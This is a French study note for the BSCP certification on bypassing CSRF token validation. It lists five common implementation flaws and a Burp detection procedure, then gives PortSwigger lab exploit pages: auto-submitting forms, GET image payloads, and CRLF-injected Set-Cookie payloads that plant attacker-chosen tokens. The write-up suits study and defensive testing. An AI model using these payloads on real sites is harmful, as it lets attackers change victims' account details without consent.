---
tags: [bscp, client-side, csrf]
niveau: practitioner
statut: en cours
---
# CSRF - Bypass de validation du jeton

## En bref
- Un jeton CSRF bien implémenté est la défense la plus fiable, mais sa valeur dépend entièrement du lien entre le jeton et la session.
- La plupart des failles viennent d'une validation partielle (seulement en POST, seulement si présent) ou d'un mauvais lien entre jeton et session (pool partagé, cookie annexe, double-submit).
- Deux grandes familles : la validation est contournable directement (le jeton n'est pas vérifié dans certaines conditions), ou la validation marche mais le lien est cassable (on peut faire valider le jeton d'un attaquant avec la session de la victime).

## Les cinq erreurs classiques
| Erreur | Signal côté serveur | Famille |
| --- | --- | --- |
| Validation dépend de la méthode HTTP | `GET` sans jeton renvoie `302` | contournement direct |
| Validation dépend de la présence du jeton | POST sans paramètre `csrf` renvoie `302` | contournement direct |
| Jeton non lié à la session | jeton d'un compte A accepté sur la session de B | lien cassable |
| Jeton lié à un cookie qui n'est pas la session | poser `csrfKey` attaquant + jeton attaquant passe | lien cassable, avec injection cookie |
| Jeton dupliqué dans un cookie (double-submit) | cookie et paramètre à la même valeur arbitraire passent | lien cassable, avec injection cookie |

## Procédure de détection
Dans Burp Repeater, avec une session valide :
1. Capturer la requête d'origine, repérer le paramètre du jeton (nom, emplacement).
2. Altérer un caractère du jeton. Attendu : `400 "Invalid CSRF token"`.
3. Supprimer entièrement le paramètre (ligne et Content-Length recalculés). Attendu : `400`. Si `302`, la validation dépend de la présence.
4. Basculer la requête en GET avec les paramètres en query string. Si `302` : la validation dépend de la méthode. Essayer aussi `?_method=POST`.
5. Ouvrir une seconde session navigateur, récupérer un nouveau jeton, remplacer dans la requête d'origine sans changer le cookie `session`. Si `302` : le jeton n'est pas lié à la session.
6. Observer les cookies renvoyés par le serveur. Si un cookie `csrfKey`, `csrf` ou `xsrf` apparaît, suspecter un lien jeton-cookie annexe.

## Variantes et exploits

### JETON-1 - Validation dépend de la méthode
| Payload | Contexte | Signal attendu | Limites |
| --- | --- | --- | --- |
| `<img src="https://LAB/change-email?email=a@b.c">` | route accepte GET | GET parti avec cookie `SameSite=None` | GET refusé par la route, SameSite `Lax` ou `Strict` |
| `<script>document.location="https://LAB/change-email?email=a@b.c"</script>` | SameSite `Lax` + GET accepté | navigation top-level, cookie envoyé | |

```html
<!-- JETON-1 bypass method en GET via img -->
<html><body>
  <img src="https://<lab-id>.web-security-academy.net/my-account/change-email?email=pwned@attacker-exploit.net">
</body></html>
```

### JETON-2 - Validation dépend de la présence
| Payload | Contexte | Signal attendu | Limites |
| --- | --- | --- | --- |
| formulaire POST sans champ `csrf` | serveur accepte l'absence du paramètre | `302`, action exécutée | échoue si l'absence est rejetée |

```html
<!-- JETON-2 bypass present -->
<html><body>
  <form action="https://<lab-id>.web-security-academy.net/my-account/change-email" method="POST">
    <input type="hidden" name="email" value="pwned@attacker-exploit.net">
  </form>
  <script>document.forms[0].submit();</script>
</body></html>
```

### JETON-3 - Jeton non lié à la session
| Payload | Contexte | Signal attendu | Limites |
| --- | --- | --- | --- |
| jeton d'un compte attaquant posé dans le formulaire | pool partagé entre comptes | action exécutée avec le cookie victime | échoue si jeton à usage unique ou lié à la session |

```html
<!-- JETON-3 bypass non-lie-session -->
<html><body>
  <form action="https://<lab-id>.web-security-academy.net/my-account/change-email" method="POST">
    <input type="hidden" name="email" value="pwned@attacker-exploit.net">
    <input type="hidden" name="csrf" value="<JETON_WIENER>">
  </form>
  <script>document.forms[0].submit();</script>
</body></html>
```

### JETON-4 - Jeton lié à un cookie annexe
Le serveur lie le jeton à un cookie distinct de `session` (souvent `csrfKey`). L'attaquant pose ce cookie annexe chez la victime via une primitive d'injection cookie (voir [[CSRF-injection-cookie]]).

| Payload | Contexte | Signal attendu | Limites |
| --- | --- | --- | --- |
| pose de `csrfKey=CLE_ATTAQUANT` via CRLF, puis submit avec `csrf=JETON_ATTAQUANT` | validation `csrfKey ↔ csrf` sans lien à la session | action exécutée | exige une primitive d'injection cookie exploitable |

```html
<!-- JETON-4 bypass cookie-annexe -->
<html><body>
  <form action="https://<lab-id>.web-security-academy.net/my-account/change-email" method="POST">
    <input type="hidden" name="email" value="pwned@attacker-exploit.net">
    <input type="hidden" name="csrf" value="<JETON_LIE_A_K>">
  </form>
  <img src="https://<lab-id>.web-security-academy.net/?search=foo%0d%0aSet-Cookie:%20csrfKey=<K>%3b%20SameSite=None" onerror="document.forms[0].submit()">
</body></html>
```
`onerror` garantit que le `Set-Cookie` du serveur a été traité par le navigateur avant que `submit()` parte.

### JETON-5 - Double-submit
Le serveur accepte si la valeur du cookie `csrf` égale la valeur du paramètre `csrf`. Aucun état serveur. L'attaquant choisit une valeur arbitraire et la pose des deux côtés.

| Payload | Contexte | Signal attendu | Limites |
| --- | --- | --- | --- |
| pose de `csrf=fake` via CRLF, puis submit avec `csrf=fake` | contrôle par égalité uniquement | action exécutée | exige une primitive d'injection cookie |

```html
<!-- JETON-5 bypass double-submit -->
<html><body>
  <form action="https://<lab-id>.web-security-academy.net/my-account/change-email" method="POST">
    <input type="hidden" name="email" value="pwned@attacker-exploit.net">
    <input type="hidden" name="csrf" value="fake">
  </form>
  <img src="https://<lab-id>.web-security-academy.net/?search=foo%0d%0aSet-Cookie:%20csrf=fake%3b%20SameSite=None" onerror="document.forms[0].submit()">
</body></html>
```

## Pièges
- Un jeton tout juste renvoyé par le serveur peut invalider les anciens de la même session. Capturer jeton et cookie au même instant pour JETON-3.
- Pour JETON-4 et JETON-5, le `onerror` de l'`<img>` ne se déclenche qu'après le traitement de la réponse HTTP. Si le serveur renvoie une image valide au lieu d'une erreur, basculer sur `onload` ou utiliser un autre déclencheur.
- Un cookie posé par CRLF doit avoir la même portée (Domain, Path) que celui que le serveur lit. Un `Set-Cookie` qui atterrit sur un Path trop restrictif ne sera pas renvoyé sur `/my-account/change-email`.
- Avec le défaut Chrome (`SameSite=Lax` implicite sur un cookie sans attribut), un POST cross-site classique ne part pas : JETON-2 doit alors basculer vers un GET top-level si la route l'accepte.

## Labs liés
- *CSRF where token validation depends on request method* (voir [[CSRF]], Lab 2).
- *CSRF where token validation depends on token being present* (Lab 3).
- *CSRF where token is not tied to user session* (Lab 4).
- *CSRF where token is tied to non-session cookie* (Lab 5).
- *CSRF where token is duplicated in cookie* (Lab 6).

## Liens
- [[CSRF]] : note principale.
- [[CSRF-injection-cookie]] : techniques d'injection de cookie nécessaires pour JETON-4 et JETON-5.
- [[Payloads-cheatsheet]] : références `CSRF-J*`.
